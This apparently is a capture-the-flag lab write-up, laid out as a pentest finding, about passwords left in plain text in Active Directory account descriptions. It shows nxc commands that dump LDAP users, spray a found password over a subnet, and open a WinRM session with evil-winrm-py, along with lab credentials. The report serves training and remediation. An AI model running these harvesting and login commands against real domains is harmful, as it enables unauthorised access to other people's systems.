---
subtitle: A verbose description
Type of vulnerabilities: Sensitive Information Disclosure
author: Menoret Titouan, Hamet Hugo
---
## Executive Summary

The LDAP domain enumeration revealed certain users stored their plain-text passwords in their account description. One of these accounts possesses administrator rights on a machine of the domain; allowing direct compromising without needing password cracking.

## Investigation & Technical Analysis

### Technical Incident Overview

Domain accounts export via _Lightweight Directory Access Protocol_ (LDAP) to spot sensible information exposed in AD attributes.

### Scope & Methodology

> **Prerequisites:**  
> -> [Dangerous services](Dangerous%20services.md)
> -> Credentials: `pentester:Password123!`
> -> DC lives on `10.42.0.42`

Tools used: `nxc`, `nxc winrm`, `evil-winrm-py`.

### Attack Chain & Detailed Findings

Unsecured credentials: [T1552](https://attack.mitre.org/techniques/T1552/)

```
$ nxc ldap DC01.HOUNDLABS.EPI -u $USER -p $PASSWORD --users-export users.txt

LDAP 10.42.0.42 389 DC01 b.smith   <never>             15
LDAP 10.42.0.42 389 DC01 k.cedepte 2026-10-06 22:47:52 9  R3m0t3Pr1v1l3g35@H4nd!
LDAP 10.42.0.42 389 DC01 d.scrip   2026-07-30 17:12:48 13 ONeT0uGhP4ssW0rdT0CrAcK!
```

For this flag, we'll only dive into the `d.scrip` user, his password being in his description.

Using `nxc winrm "10.42.0.0/24" -u d.scrip -p 'ONeT0uGhP4ssW0rdT0CrAcK!'`, we get the information that he's administrator on `PROCYON` (IP: `10.42.0.106`).

We can then connect to the machine using `evil-winrm-py --ip 10.42.0.106 -u d.scrip -p 'ONeT0uGhP4ssW0rdT0CrAcK!'`, and get the flag, located at `Desktop/flag6.txt`.

### Root Cause Analysis

Plain-text password stored in the `description` field of the `d.scrip` AD account. This field is available for consultation to every user in the AD.

### Indicators of Compromise

- Compromised account : `d.scrip`
- Compromised host : `PROCYON` (IP: `10.42.0.106`)
- Accounts with suspicious descriptions (not yet exploited): `b.smith`, `k.cedepte`

## Impact Analysis

Estimated CVSS : [**High (8.8)**](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator?vector=AV:N%2FAC:L%2FPR:L%2FUI:N%2FS:U%2FC:H%2FI:H%2FA:H&version=3.0)  
Administrator rights obtained without password cracking, from a simple LDAP export.

## Remediation & Recommendations

Users shouldn't store any sensitive information in public-accessible AD fields (in that case, their account descriptions).
